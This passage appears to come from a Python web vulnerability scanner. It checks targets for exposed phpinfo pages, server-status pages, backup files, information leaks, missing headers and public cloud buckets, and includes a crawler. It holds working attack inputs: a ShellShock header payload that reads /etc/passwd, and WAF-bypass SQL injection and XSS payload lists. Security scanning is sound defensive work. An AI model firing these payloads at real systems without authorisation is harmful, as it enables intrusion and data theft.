        "/phpinfo.php", "/info.php", "/test.php", "/php_info.php",
        "/phptest.php", "/_info.php", "/phps.php",
    ]
    for path in PHP_INFO_PATHS:
        try:
            r = rget(base + path, timeout=TIMEOUT)
            if r.status_code == 200 and "phpinfo()" in r.text and "PHP Version" in r.text:
                vuln(f"PHP info page exposed: {path}", "High")
                add("srv_hardening", {
                    "severity": "High",
                    "title": f"PHP Info Page Exposed ({path})",
                    "description": f"phpinfo() at {base + path} reveals PHP version, loaded modules, configuration, file paths, and environment variables.",
                    "recommendation": "Remove phpinfo() files from production servers immediately.",
                    "url": base + path,
                })
                break
        except Exception: pass

    # 3. Apache server-status / server-info
    for path, label in [("/server-status", "Apache server-status"), ("/server-info", "Apache server-info")]:
        try:
            r = rget(base + path, timeout=TIMEOUT)
            if r.status_code == 200:
                indicators = ["Apache Server Status", "Server Version", "Total Accesses", "Server Information"]
                if any(ind in r.text for ind in indicators):
                    vuln(f"{label} exposed at {path}", "Medium")
                    add("srv_hardening", {
                        "severity": "Medium",
                        "title": f"{label} Exposed",
                        "description": f"{label} page at {base + path} reveals real-time request stats, worker status, server version, and loaded modules.",
                        "recommendation": f"Restrict access to {path} by IP or disable it entirely via Apache configuration.",
                        "url": base + path,
                    })
        except Exception: pass

    # 4. CGI ShellShock
    SHELLSHOCK_PATHS = [
        "/cgi-bin/test.cgi", "/cgi-bin/test-cgi", "/cgi-bin/status",
        "/cgi-bin/printenv", "/cgi-bin/environment.cgi",
    ]
    SS_HEADER = {"User-Agent": "() { :;}; echo; echo; /bin/cat /etc/passwd",
                 "Referer": "() { :;}; echo; echo; /bin/cat /etc/passwd"}
    for path in SHELLSHOCK_PATHS:
        try:
            r = _sess.get(base + path, headers=SS_HEADER, timeout=TIMEOUT)
            if r.status_code == 200 and ("root:x:" in r.text or "root:0:" in r.text):
                vuln(f"ShellShock (CVE-2014-6271) confirmed at {path}!", "Critical")
                add("srv_hardening", {
                    "severity": "Critical",
                    "title": "ShellShock CGI Vulnerability (CVE-2014-6271)",
                    "description": f"The CGI script at {base + path} is vulnerable to ShellShock. Remote code execution is confirmed via /bin/cat /etc/passwd output.",
                    "recommendation": "Update bash to a patched version immediately. Disable vulnerable CGI scripts. Apply server patches.",
                    "url": base + path,
                })
                break
            elif r.status_code == 200 and "cgi" in r.text.lower():
                warn(f"CGI script exists at {path} — ShellShock check inconclusive")
        except Exception: pass

    # 5. Backup file deep scan
    BACKUP_EXTS = [".bak", ".old", ".orig", ".save", ".swp", ".tmp", "~", ".backup",
                   ".copy", ".dist", ".1", ".2"]
    # Try common filenames with backup extensions
    COMMON_FILES = ["index", "config", "configuration", "settings", "database",
                    "db", "admin", "login", "setup", "install", "web", "app"]
    _found_backup = threading.Event()

    def _check_backup(fname, ext):
        if _found_backup.is_set(): return
        bpath = f"/{fname}{ext}"
        try:
            r = rget(base + bpath, timeout=5)
            if r.status_code == 200 and len(r.content) > 50:
                # Quick check that it's not just a 200 for everything
                r404 = rget(base + "/thisfiledoesnotexist_xyz123.bak", timeout=4)
                if r404.status_code == 200:
                    return  # soft 404
                _found_backup.set()
                vuln(f"Backup file accessible: {bpath}", "High")
                add("srv_hardening", {
                    "severity": "High",
                    "title": f"Backup File Exposed ({bpath})",
                    "description": f"A backup copy of a source file is publicly accessible at {base + bpath}. This may contain database credentials, API keys, or application logic.",
                    "recommendation": "Remove all backup files from web-accessible directories. Configure web server to deny access to backup extensions.",
                    "url": base + bpath,
                })
        except Exception: pass

    tasks = [(f, e) for f in COMMON_FILES for e in BACKUP_EXTS]
    with ThreadPoolExecutor(max_workers=15) as ex:
        futs = [ex.submit(_check_backup, f, e) for f, e in tasks]
        for ft in as_completed(futs): _pass(ft)

    # 6. IIS short filename (tilde) enumeration
    try:
        r_tilde = rget(base + "/a~1/a.aspx", timeout=min(TIMEOUT, 5))
        r_normal = rget(base + "/abcdefghijklmnop.aspx", timeout=min(TIMEOUT, 5))
        if r_tilde.status_code == 400 and r_normal.status_code == 404:
            warn("IIS short filename enumeration (tilde ~) may be possible")
            add("srv_hardening", {
                "severity": "Low",
                "title": "IIS Short Filename Enumeration (Tilde ~)",
                "description": "IIS may be vulnerable to 8.3 filename enumeration via the tilde (~) character, allowing attackers to discover hidden files and directories.",
                "recommendation": "Disable 8.3 filename generation on NTFS volumes: 'fsutil behavior set disable8dot3 1'. Apply IIS patches.",
                "url": base + "/a~1/",
            })
    except Exception: pass

    good("Server hardening scan complete")
    _module_done("srv_hardening")


# ═══ MODULE 56 — INFORMATION DISCLOSURE ═════════════════════════
def info_disclosure_scan(url):
    if _module_skip("info_disclosure"): info("Skipping Info Disclosure (already done)"); return
    section("MODULE 56 — INFORMATION DISCLOSURE","📰")

    # Patterns for private IPs
    PRIVATE_IP_RE = re.compile(
        r'\b(10\.\d{1,3}\.\d{1,3}\.\d{1,3}'
        r'|172\.(1[6-9]|2\d|3[01])\.\d{1,3}\.\d{1,3}'
        r'|192\.168\.\d{1,3}\.\d{1,3}'
        r'|127\.\d{1,3}\.\d{1,3}\.\d{1,3})\b'
    )

    # Stack trace / debug patterns
    STACK_PATTERNS = [
        (r'Traceback \(most recent call last\)',              "Python stack trace"),
        (r'File ".*\.py", line \d+',                         "Python file path disclosure"),
        (r'at [\w\.]+\([\w\.]+\.java:\d+\)',                 "Java stack trace"),
        (r'in [\w/\\]+\.php on line \d+',                    "PHP error with file path"),
        (r'ErrorException.*app[/\\]',                        "Laravel/PHP exception"),
        (r'ActiveRecord::',                                   "Ruby on Rails error"),
        (r'Django.*Traceback',                                "Django debug page"),
        (r'Microsoft.*OLE DB.*error',                        "MSSQL OLE DB error"),
        (r'ORA-\d{5}:',                                      "Oracle DB error"),
        (r'PostgreSQL.*ERROR',                               "PostgreSQL error"),
        (r'mysql_fetch_array\(\)',                           "MySQL function exposure"),
        (r'You have an error in your SQL syntax',            "MySQL SQL error"),
        (r'SQLSTATE\[\w+\]',                                 "PDO SQL error"),
        (r'Microsoft VBScript runtime error',                "VBScript runtime error"),
        (r'System\.Web\.HttpUnhandledException',             "ASP.NET unhandled exception"),
    ]

    # Debug mode indicators
    DEBUG_PATTERNS = [
        (r'APP_DEBUG\s*=\s*true',                "Laravel debug mode on"),
        (r'DEBUG\s*=\s*True',                    "Django debug mode on"),
        (r'display_errors\s*=\s*On',             "PHP display_errors On"),
        (r'"debug"\s*:\s*true',                  "JSON debug flag"),
        (r'X-Debug-Token',                       "Symfony debug toolbar"),
        (r'Whoops!.*pretty error handler',       "Whoops! debug handler"),
    ]

    # HTML comment sensitive patterns
    COMMENT_PATTERNS = [
        (r'<!--.*password.*-->',    "Password in HTML comment"),
        (r'<!--.*passwd.*-->',      "Password in HTML comment"),
        (r'<!--.*secret.*-->',      "Secret in HTML comment"),
        (r'<!--.*api.?key.*-->',    "API key in HTML comment"),
        (r'<!--.*token.*-->',       "Token in HTML comment"),
        (r'<!--.*TODO.*-->',        "TODO comment exposed"),
        (r'<!--.*FIXME.*-->',       "FIXME comment exposed"),
        (r'<!--.*admin.*-->',       "Admin note in HTML comment"),
    ]

    # PII patterns
    PII_PATTERNS = [
        (r'\b4[0-9]{12}(?:[0-9]{3})?\b',               "Visa card number"),
        (r'\b5[1-5][0-9]{14}\b',                        "MasterCard number"),
        (r'\b3[47][0-9]{13}\b',                         "Amex card number"),
        (r'\b\d{3}-\d{2}-\d{4}\b',                     "SSN pattern (US)"),
    ]

    try:
        r = rget(url, timeout=TIMEOUT)
        body = r.text
        headers_str = str(r.headers)

        # 1. Private IP in response
        priv_ips = set(PRIVATE_IP_RE.findall(body + headers_str))
        # Filter common false positives:
        # 127.x in body is often a localhost reference in docs/config examples — keep only if in headers
        priv_ips_body    = {ip for ip in PRIVATE_IP_RE.findall(body)         if not ip.startswith("127.")}
        priv_ips_headers = set(PRIVATE_IP_RE.findall(headers_str))   # all including 127.x in headers
        priv_ips = priv_ips_body | priv_ips_headers
        if priv_ips:
            for ip in priv_ips:
                warn(f"Private IP disclosed: {ip}")
            add("info_disclosure", {
                "severity": "Medium",
                "title": f"Private IP Address Disclosed ({', '.join(priv_ips)})",
                "description": f"Internal IP address(es) {', '.join(priv_ips)} found in HTTP response. Reveals internal network topology.",
                "recommendation": "Configure web server and application to strip internal IP addresses from responses and headers.",
                "url": url,
            })

        # 2. Stack traces
        for pattern, label in STACK_PATTERNS:
            if re.search(pattern, body, re.I):
                vuln(f"Stack trace / error disclosure: {label}", "Medium")
                add("info_disclosure", {
                    "severity": "Medium",
                    "title": f"Stack Trace Disclosed — {label}",
                    "description": f"The application returns detailed error information ({label}) in HTTP responses. Attackers gain file paths, line numbers, and technology stack details.",
                    "recommendation": "Disable debug mode in production. Configure custom error pages. Catch exceptions gracefully.",
                    "url": url,
                })
                break   # one finding per page

        # 3. Debug mode
        for pattern, label in DEBUG_PATTERNS:
            if re.search(pattern, body, re.I):
                vuln(f"Debug mode active: {label}", "High")
                add("info_disclosure", {
                    "severity": "High",
                    "title": f"Debug Mode Enabled — {label}",
                    "description": f"Debug mode indicator found: '{label}'. Debug mode exposes full stack traces, environment variables, and application internals to end users.",
                    "recommendation": "Set DEBUG=False / APP_DEBUG=false / display_errors=Off in production configuration.",
                    "url": url,
                })
                break

        # 4. HTML comments with sensitive content
        for pattern, label in COMMENT_PATTERNS:
            match = re.search(pattern, body, re.I)
            if match:
                snippet = match.group(0)[:100]
                warn(f"Sensitive HTML comment: {label}")
                add("info_disclosure", {
                    "severity": "Low",
                    "title": f"Sensitive Data in HTML Comment — {label}",
                    "description": f"An HTML comment contains potentially sensitive information: '{snippet}'",
                    "recommendation": "Remove all sensitive comments from production HTML. Use server-side templating to avoid exposing internal notes.",
                    "url": url,
                })

        # 5. PII patterns
        for pattern, label in PII_PATTERNS:
            if re.search(pattern, body):
                vuln(f"PII pattern detected: {label}", "High")
                add("info_disclosure", {
                    "severity": "High",
                    "title": f"Potential PII in Response — {label}",
                    "description": f"Response body contains a pattern matching {label}. If real, this constitutes a data breach under GDPR and PCI DSS.",
                    "recommendation": "Mask or truncate sensitive data before rendering in responses. Conduct full data flow audit.",
                    "url": url,
                })

        # 6. Server header version disclosure
        server_hdr = r.headers.get("Server","")
        x_powered = r.headers.get("X-Powered-By","")
        for hdr_val, hdr_name in [(server_hdr, "Server"), (x_powered, "X-Powered-By")]:
            if hdr_val and re.search(r'\d+\.\d+', hdr_val):
                info(f"Version in {hdr_name} header: {hdr_val}")
                add("info_disclosure", {
                    "severity": "Low",
                    "title": f"Software Version Disclosed in {hdr_name} Header",
                    "description": f"{hdr_name}: {hdr_val} — Exact version aids attackers in finding known CVEs for this software.",
                    "recommendation": f"Remove or genericize the {hdr_name} header in web server configuration.",
                    "url": url,
                })

    except Exception as e:
        info(f"Info disclosure scan error: {e}")

    good("Information disclosure scan complete")
    _module_done("info_disclosure")


# ═══ MODULE 57 — ZAP-STYLE PASSIVE ANALYSIS ══════════════════════
def zap_passive_scan(url):
    if _module_skip("zap_passive"): info("Skipping ZAP Passive (already done)"); return
    section("MODULE 57 — ZAP-STYLE PASSIVE ANALYSIS","🔬")

    parsed = urlparse(url)
    base = f"{parsed.scheme}://{parsed.netloc}"
    is_https = parsed.scheme == "https"

    try:
        r = rget(url, timeout=TIMEOUT)
        body = r.text
        hdrs = r.headers

        # 1. Mixed content — HTTPS page loading HTTP resources
        if is_https:
            http_resources = re.findall(
                r'(?:src|href|action|data-src)\s*=\s*["\']http://([^"\']+)["\']', body, re.I)
            if http_resources:
                warn(f"Mixed content detected — {len(http_resources)} HTTP resource(s) on HTTPS page")
                add("zap_passive", {
                    "severity": "Medium",
                    "title": f"Mixed Content — HTTP Resources on HTTPS Page ({len(http_resources)} item(s))",
                    "description": f"HTTPS page loads {len(http_resources)} resource(s) over insecure HTTP: {http_resources[0]}... Browsers block mixed content; attackers can intercept HTTP resources.",
                    "recommendation": "Replace all HTTP resource URLs with HTTPS equivalents. Use Content-Security-Policy to enforce HTTPS-only resource loading.",
                    "url": url,
                })

        # 2. Insecure form action (HTTP form on HTTPS page)
        if is_https:
            http_forms = re.findall(r'<form[^>]+action\s*=\s*["\']http://[^"\']+["\']', body, re.I)
            if http_forms:
                vuln(f"Insecure form action: form posts to HTTP from HTTPS page", "High")
                add("zap_passive", {
                    "severity": "High",
                    "title": "Insecure Form Action — Form Posts Over HTTP",
                    "description": "An HTTPS page contains a form with an HTTP action URL. User input (including passwords) is submitted unencrypted.",
                    "recommendation": "Change all form action URLs to use HTTPS.",
                    "url": url,
                })

        # 3. Autocomplete on password fields
        if re.search(r'<input[^>]+type\s*=\s*["\']password["\'][^>]+>', body, re.I):
            # Check if autocomplete=off is NOT set
            pwd_fields = re.findall(r'<input[^>]+type\s*=\s*["\']password["\'][^>]+>', body, re.I)
            for field in pwd_fields:
                if "autocomplete" not in field.lower():
                    warn("Password field missing autocomplete='off'")
                    add("zap_passive", {
                        "severity": "Low",
                        "title": "Password Field Without autocomplete='off'",
                        "description": "Password input field does not set autocomplete='off'. Browsers may cache the password, exposing it on shared/public devices.",
                        "recommendation": "Add autocomplete='off' or autocomplete='new-password' to all password input fields.",
                        "url": url,
                    })
                    break

        # 4. Cache headers on potentially authenticated pages
        cache_ctrl = hdrs.get("Cache-Control","")
        pragma = hdrs.get("Pragma","")
        # URL-based check uses specific path segments; body check uses more specific phrases
        URL_AUTH_PATHS  = ["logout", "dashboard", "my-account", "admin", "profile"]
        BODY_AUTH_SIGNS = ["logout", "sign out", "my account", "my dashboard",
                           "welcome back", "account settings", "you are logged in"]
        page_has_auth = (
            any(ind in url.lower() for ind in URL_AUTH_PATHS) or
            any(ind in body[:3000].lower() for ind in BODY_AUTH_SIGNS)
        )
        if page_has_auth:
            if "no-store" not in cache_ctrl.lower() and "no-cache" not in cache_ctrl.lower():
                warn("Authenticated/sensitive page may be cached by browser/proxy")
                add("zap_passive", {
                    "severity": "Medium",
                    "title": "Sensitive Page May Be Browser-Cached",
                    "description": f"Page at {url} appears to contain user-specific or authenticated content but Cache-Control header does not include no-store/no-cache. Shared browsers may expose session data.",
                    "recommendation": "Set 'Cache-Control: no-store, no-cache, must-revalidate' and 'Pragma: no-cache' on all authenticated/sensitive pages.",
                    "url": url,
                })

        # 5. robots.txt sensitive paths
        try:
            r_robots = rget(base + "/robots.txt", timeout=min(TIMEOUT, 5))
            if r_robots.status_code == 200:
                SENSITIVE_ROBOT_PATHS = [
                    "/admin", "/administrator", "/backup", "/config", "/database",
                    "/db", "/private", "/secret", "/logs", "/staging", "/dev",
                    "/api", "/internal", "/uploads", "/files",
                ]
                disallowed = re.findall(r'(?:Disallow|Allow):\s*(/[^\s]+)', r_robots.text, re.I)
                sensitive_exposed = [p for p in disallowed
                                     if any(s in p.lower() for s in SENSITIVE_ROBOT_PATHS)]
                if sensitive_exposed:
                    warn(f"robots.txt reveals sensitive paths: {sensitive_exposed[:5]}")
                    add("zap_passive", {
                        "severity": "Low",
                        "title": f"robots.txt Reveals Sensitive Paths ({len(sensitive_exposed)} path(s))",
                        "description": f"robots.txt contains entries for potentially sensitive paths: {', '.join(sensitive_exposed[:5])}. While robots.txt aims to hide these from search engines, it simultaneously advertises them to attackers.",
                        "recommendation": "Remove sensitive paths from robots.txt. Use authentication to protect sensitive paths rather than relying on robots.txt exclusion.",
                        "url": base + "/robots.txt",
                    })
        except Exception: pass

        # 6. Referrer-Policy header
        if "Referrer-Policy" not in hdrs and "referrer-policy" not in {k.lower() for k in hdrs}:
            info("Referrer-Policy header missing")
            add("zap_passive", {
                "severity": "Low",
                "title": "Referrer-Policy Header Missing",
                "description": "Without a Referrer-Policy header, browsers may send full URL (including sensitive query parameters) as Referer to third-party sites linked from this page.",
                "recommendation": "Add: 'Referrer-Policy: strict-origin-when-cross-origin'",
                "url": url,
            })

        # 7. Permissions-Policy header (formerly Feature-Policy)
        if "Permissions-Policy" not in hdrs and "permissions-policy" not in {k.lower() for k in hdrs}:
            info("Permissions-Policy header missing")
            add("zap_passive", {
                "severity": "Low",
                "title": "Permissions-Policy Header Missing",
                "description": "Without Permissions-Policy, any embedded third-party script can access camera, microphone, geolocation, and other browser APIs.",
                "recommendation": "Add: 'Permissions-Policy: camera=(), microphone=(), geolocation=(), payment=()'",
                "url": url,
            })

        # 8. Verbose response size anomaly (potential data dump)
        content_len = len(body)
        if content_len > 500_000:   # > 500KB response
            warn(f"Unusually large response: {content_len // 1024}KB — possible data dump")
            add("zap_passive", {
                "severity": "Low",
                "title": f"Unusually Large HTTP Response ({content_len // 1024} KB)",
                "description": f"The server returned a {content_len // 1024}KB response which may indicate excessive data exposure, debug output, or a data dump.",
                "recommendation": "Review this endpoint for unintended data disclosure. Paginate large datasets. Restrict debug output in production.",
                "url": url,
            })

    except Exception as e:
        info(f"ZAP passive scan error: {e}")

    good("ZAP-style passive analysis complete")
    _module_done("zap_passive")



# ═══════════════════════════════════════════════════════════════════════
#  v11.5 — ENHANCED GLOBAL STRUCTURES
# ═══════════════════════════════════════════════════════════════════════

# CVE database: technology → known CVEs
CVE_DB = {
    "Apache": [
        {"id":"CVE-2021-41773","cvss":9.8,"desc":"Path traversal and RCE in Apache 2.4.49"},
        {"id":"CVE-2021-42013","cvss":9.8,"desc":"Path traversal RCE Apache 2.4.49-2.4.50"},
        {"id":"CVE-2017-7679", "cvss":9.8,"desc":"mod_mime buffer overread"},
        {"id":"CVE-2022-22720","cvss":9.8,"desc":"HTTP request smuggling"},
        {"id":"CVE-2021-26691","cvss":9.8,"desc":"mod_session heap overflow"},
    ],
    "nginx": [
        {"id":"CVE-2021-23017","cvss":9.4,"desc":"Off-by-one in DNS resolver (1-byte heap write)"},
        {"id":"CVE-2019-9511", "cvss":7.5,"desc":"HTTP/2 Data Dribble DoS"},
        {"id":"CVE-2017-7529", "cvss":7.5,"desc":"Integer overflow in range filter"},
        {"id":"CVE-2013-2028", "cvss":7.5,"desc":"Stack-based buffer overflow in chunked transfer"},
    ],
    "PHP": [
        {"id":"CVE-2022-31628","cvss":9.8,"desc":"Uncontrolled resource consumption"},
        {"id":"CVE-2021-21705","cvss":5.3,"desc":"Insufficient FILTER_VALIDATE_URL check"},
        {"id":"CVE-2019-11043","cvss":9.8,"desc":"PHP-FPM env_path buffer underflow → RCE"},
        {"id":"CVE-2018-7314", "cvss":9.8,"desc":"imap_open command injection"},
    ],
    "WordPress": [
        {"id":"CVE-2022-21664","cvss":8.8,"desc":"SQL injection in WP_Query"},
        {"id":"CVE-2022-21663","cvss":8.8,"desc":"Object injection via metadata"},
        {"id":"CVE-2021-39200","cvss":5.3,"desc":"REST API information disclosure"},
        {"id":"CVE-2021-39201","cvss":6.4,"desc":"Admin email disclosure"},
    ],
    "Drupal": [
        {"id":"CVE-2018-7600","cvss":9.8,"desc":"Drupalgeddon2 — Remote Code Execution"},
        {"id":"CVE-2018-7602","cvss":9.8,"desc":"Drupalgeddon2 follow-up RCE"},
        {"id":"CVE-2019-6340","cvss":9.8,"desc":"Remote code execution via REST API"},
    ],
    "Joomla": [
        {"id":"CVE-2023-23752","cvss":5.3,"desc":"Improper access check on REST API"},
        {"id":"CVE-2021-26034","cvss":7.5,"desc":"Inadequate access check in core"},
        {"id":"CVE-2015-8562", "cvss":9.8,"desc":"Remote code execution via session data"},
    ],
    "OpenSSL": [
        {"id":"CVE-2022-0778","cvss":7.5,"desc":"Infinite loop in BN_mod_sqrt — DoS"},
        {"id":"CVE-2021-3711","cvss":9.8,"desc":"SM2 decryption buffer overflow"},
        {"id":"CVE-2014-0160","cvss":7.5,"desc":"Heartbleed — TLS heartbeat memory leak"},
    ],
    "IIS": [
        {"id":"CVE-2022-21907","cvss":9.8,"desc":"HTTP Protocol Stack remote code execution"},
        {"id":"CVE-2021-31166","cvss":9.8,"desc":"HTTP Protocol Stack DoS"},
        {"id":"CVE-2017-7269", "cvss":9.8,"desc":"WebDAV ScStoragePathFromUrl buffer overflow"},
    ],
    "Tomcat": [
        {"id":"CVE-2020-1938","cvss":9.8,"desc":"Ghostcat — AJP file read/RCE"},
        {"id":"CVE-2019-0232","cvss":9.8,"desc":"Remote code execution on Windows CGI"},
        {"id":"CVE-2017-12615","cvss":8.1,"desc":"PUT method file upload"},
    ],
    "Django": [
        {"id":"CVE-2022-28347","cvss":9.8,"desc":"SQL injection in QuerySet.annotate"},
        {"id":"CVE-2021-35042","cvss":9.8,"desc":"SQL injection in QuerySet.order_by"},
    ],
    "Laravel": [
        {"id":"CVE-2021-3129","cvss":9.8,"desc":"Remote code execution via Ignition debug mode"},
    ],
    "Spring": [
        {"id":"CVE-2022-22965","cvss":9.8,"desc":"Spring4Shell — RCE via data binding"},
        {"id":"CVE-2022-22963","cvss":9.8,"desc":"Spring Cloud Function RCE via SpEL"},
        {"id":"CVE-2021-22053","cvss":9.8,"desc":"Spring Framework RCE"},
    ],
    "Redis": [
        {"id":"CVE-2022-0543","cvss":10.0,"desc":"Lua sandbox escape → RCE"},
        {"id":"CVE-2021-32761","cvss":8.8,"desc":"Integer overflow via BITFIELD"},
    ],
    "Elasticsearch": [
        {"id":"CVE-2021-22144","cvss":6.5,"desc":"Uncontrolled resource consumption"},
        {"id":"CVE-2015-1427","cvss":10.0,"desc":"Groovy sandbox escape → RCE"},
    ],
    "Struts": [
        {"id":"CVE-2017-5638","cvss":10.0,"desc":"Equifax breach — RCE via Content-Type"},
        {"id":"CVE-2018-11776","cvss":9.8,"desc":"Remote code execution without namespace"},
    ],
}

# WAF Bypass payload variants
WAF_BYPASS_SQLI = [
    "' /*!OR*/ '1'='1'--",
    "'/**/OR/**/1=1--",
    "' OR 1=1-- -",
    "1' /*!UNION*/ /*!SELECT*/ NULL,NULL--",
    "1' uNiOn SeLeCt NULL,NULL--",
    "' OR 'x'='x",
    "';%09SELECT%09NULL--",
    "' OR 1=1#",
    "1' AND SLEEP(3)--",
    "1'; WAITFOR DELAY '0:0:3'--",
    "1' AND (SELECT * FROM (SELECT(SLEEP(3)))A)--",
    "' OR SLEEP(3)#",
    "' OR pg_sleep(3)--",
    "1; SELECT CASE WHEN (1=1) THEN pg_sleep(3) ELSE pg_sleep(0) END--",
    "1 AND 1=CONVERT(int,(SELECT TOP 1 name FROM sysobjects WHERE xtype='U'))--",
]

WAF_BYPASS_XSS = [
    "<ScRiPt>alert(1)</ScRiPt>",
    "<img/src='x'onerror=alert(1)>",
    "<svg/onload=&#97;lert(1)>",
    "<%2fscript><script>alert(1)</script>",
    '<img src=x onerror="&#97;lert(1)">',
    "<<script>alert(1)//<</script>",
    "<script>\u0061lert(1)</script>",
    "';alert(String.fromCharCode(88,83,83))//",
    "<IMG SRC=&#106;&#97;&#118;&#97;&#115;&#99;&#114;&#105;&#112;&#116;&#58;&#97;&#108;&#101;&#114;&#116;&#40;&#49;&#41;>",
    "<a href=javascript:alert(1)>click</a>",
]

# ═══════════════════════════════════════════════════════════════════════
#  MODULE 58 — WEB CRAWLER / SPIDER
# ═══════════════════════════════════════════════════════════════════════
# Global crawled URLs — shared with other modules
CRAWLED_URLS   = set()
CRAWLED_FORMS  = []  # list of dicts {url, method, params}
CRAWLED_PARAMS = {}  # url → list of params found

def web_crawler_scan(url):
    """Spider the target site to discover endpoints, forms, and parameters."""
    if _module_skip("crawler"): info("Skipping Crawler (already done)"); return
    section("MODULE 58 — WEB CRAWLER / SPIDER","🕷️")

    parsed = urlparse(url)
    base   = f"{parsed.scheme}://{parsed.netloc}"
    domain = parsed.netloc

    visited = set()
    to_visit = {url}
    max_pages = 60  # limit for performance
    forms_found = []

    try:
        from html.parser import HTMLParser

        class _LinkParser(HTMLParser):
            def __init__(self):
                super().__init__()
                self.links  = []
                self.forms  = []
                self._form  = None

            def handle_starttag(self, tag, attrs):
                a = dict(attrs)
                if tag == "a" and a.get("href"):
                    self.links.append(a["href"])
                elif tag == "form":
                    self._form = {"method": a.get("method","get").upper(),
                                  "action": a.get("action",""), "inputs": []}
                elif tag in ("input","textarea","select") and self._form is not None:
                    name = a.get("name")
                    if name:
                        self._form["inputs"].append({"name": name,
                                                      "type": a.get("type","text"),
                                                      "value": a.get("value","")})

            def handle_endtag(self, tag):
                if tag == "form" and self._form is not None:
                    self.forms.append(self._form)
                    self._form = None

        while to_visit and len(visited) < max_pages:
            current = to_visit.pop()
            if current in visited: continue
            visited.add(current)

            try:
                r = rget(current, timeout=TIMEOUT, allow_redirects=True)
                if "text/html" not in r.headers.get("Content-Type",""):
                    continue

                parser = _LinkParser()
                parser.feed(r.text)

                # Process links
                for href in parser.links:
                    abs_url = urljoin(current, href)
                    p = urlparse(abs_url)
                    if p.netloc == domain and abs_url not in visited:
                        # Only follow same-domain links
                        to_visit.add(abs_url.split("#")[0])  # strip fragment

                # Process forms
                for form in parser.forms:
                    action = urljoin(current, form["action"]) if form["action"] else current
                    p = urlparse(action)
                    if p.netloc == domain or not form["action"]:
                        forms_found.append({
                            "url": action,
                            "method": form["method"],
                            "params": [i["name"] for i in form["inputs"]],
                        })

                # Extract query params
                qparams = parse_qs(urlparse(current).query)
                if qparams:
                    CRAWLED_PARAMS[current] = list(qparams.keys())

            except Exception:
                pass

        # Store globally for other modules
        CRAWLED_URLS.update(visited)
        CRAWLED_FORMS.extend(forms_found)

        info(f"Crawler: {len(visited)} pages visited")
        info(f"Crawler: {len(forms_found)} forms found")
        info(f"Crawler: {len(CRAWLED_PARAMS)} URLs with parameters")

        if forms_found:
            add("param_discover", {
                "severity": "Info",
                "confirmed": True,
                "title": f"Web Crawler: {len(visited)} Pages Discovered, {len(forms_found)} Forms",
                "description": f"Crawler mapped {len(visited)} unique URLs and found {len(forms_found)} HTML forms with {sum(len(f['params']) for f in forms_found)} total input fields.",
                "recommendation": "Review all discovered forms for injection vulnerabilities. Remove unused endpoints.",
                "url": url,
                "evidence": f"Endpoints: {len(visited)} | Forms: {len(forms_found)}",
            })

        # Report interesting URLs found
        interesting_paths = [u for u in visited if any(x in u.lower() for x in
                             ["/admin","/api/","/backup","/upload","/debug","/config","/login",
                              "/password","/reset","/register","/signup","/dashboard","/graphql",
                              "/swagger","/actuator","/phpinfo","/env","/health"])]
        if interesting_paths:
            warn(f"Crawler found {len(interesting_paths)} interesting endpoints")
            add("param_discover", {
                "severity": "Medium",
                "confirmed": True,
                "title": f"Crawler: {len(interesting_paths)} Sensitive Endpoints Discovered",
                "description": f"Spider found potentially sensitive paths: {', '.join(interesting_paths[:10])}",
                "recommendation": "Audit each discovered sensitive endpoint for authentication and authorization controls.",
                "url": url,
                "evidence": " | ".join(interesting_paths[:5]),
            })

    except Exception as e:
        info(f"Crawler error: {e}")

    good("Web crawler complete")
    _module_done("crawler")


# ═══════════════════════════════════════════════════════════════════════
#  MODULE 59 — CLOUD STORAGE EXPOSURE (S3 / GCS / Azure)
# ═══════════════════════════════════════════════════════════════════════
def cloud_bucket_scan(url):
    if _module_skip("cloud_bucket"): return
    section("MODULE 59 — CLOUD STORAGE EXPOSURE","☁️")

    parsed  = urlparse(url)
    domain  = parsed.hostname or ""
    if _is_ip_or_local(domain):
        info(f"Target '{domain}' is an IP/localhost — no company name to derive bucket names, skipping")
        _module_done("cloud_bucket"); return
    # Strip TLD/subdomains to get company name variants
    parts   = domain.split(".")
    company = parts[-2] if len(parts) >= 2 else parts[0]
    # Sanitize company name
    company = re.sub(r"[^a-z0-9-]", "", company.lower())

    # Bucket name variants to try
    variants = [
        company, f"{company}-backup", f"{company}-data", f"{company}-files",
        f"{company}-assets", f"{company}-media", f"{company}-uploads",
        f"{company}-static", f"{company}-images", f"{company}-logs",
        f"{company}-dev", f"{company}-staging", f"{company}-prod",
        f"{company}-public", f"{company}-private", f"{company}-storage",
        f"backup-{company}", f"static-{company}", f"assets-{company}",
        f"{company}backup", f"{company}files", f"{company}data",
    ]

    # S3 bucket URL patterns
    s3_patterns = [
        "https://{}.s3.amazonaws.com/",
        "https://s3.amazonaws.com/{}/",
        "https://{}.s3.us-east-1.amazonaws.com/",
        "https://{}.s3.eu-west-1.amazonaws.com/",
    ]
    # GCS patterns
    gcs_patterns = [
        "https://storage.googleapis.com/{}/",
        "https://{}.storage.googleapis.com/",
    ]
    # Azure patterns
    azure_patterns = [
        "https://{}.blob.core.windows.net/",
        "https://{}.blob.core.windows.net/$web/",
    ]

    # Also check if the target site references cloud buckets in its HTML
    try:
        r = rget(url, timeout=TIMEOUT)
        body = r.text
        # Find any S3/GCS/Azure bucket references
        s3_refs = re.findall(r'(https?://[a-z0-9.-]+\.s3(?:\.[a-z0-9-]+)?\.amazonaws\.com[/\w.-]*)', body, re.I)
        gcs_refs = re.findall(r'(https?://(?:storage\.googleapis\.com/[a-z0-9._-]+|[a-z0-9._-]+\.storage\.googleapis\.com)[/\w.-]*)', body, re.I)
        az_refs  = re.findall(r'(https?://[a-z0-9]+\.blob\.core\.windows\.net[/\w.-]*)', body, re.I)

        all_refs = list(set(s3_refs + gcs_refs + az_refs))
        if all_refs:
            warn(f"Found {len(all_refs)} cloud storage references in page source")
            for ref_url in all_refs[:5]:
                try:
                    r2 = rget(ref_url, timeout=5)
                    if r2.status_code == 200:
                        vuln(f"Publicly accessible cloud storage: {ref_url}", "High")
                        add("cloud_bucket", {
                            "severity": "High",
                            "confirmed": True,
                            "title": f"Publicly Accessible Cloud Storage Bucket",
                            "description": f"Cloud storage bucket is publicly readable: {ref_url}. Data in this bucket is accessible without authentication.",
                            "recommendation": "Set bucket ACL to private. Use IAM policies. Enable server-side access logging.",
                            "url": ref_url,
                            "evidence": f"HTTP {r2.status_code} returned {len(r2.text)} bytes from {ref_url}",
                        })
                    elif r2.status_code == 403:
                        info(f"Cloud bucket exists but access denied: {ref_url}")
                        add("cloud_bucket", {
                            "severity": "Low",
                            "confirmed": True,
                            "title": f"Cloud Storage Bucket Detected (Access Denied)",
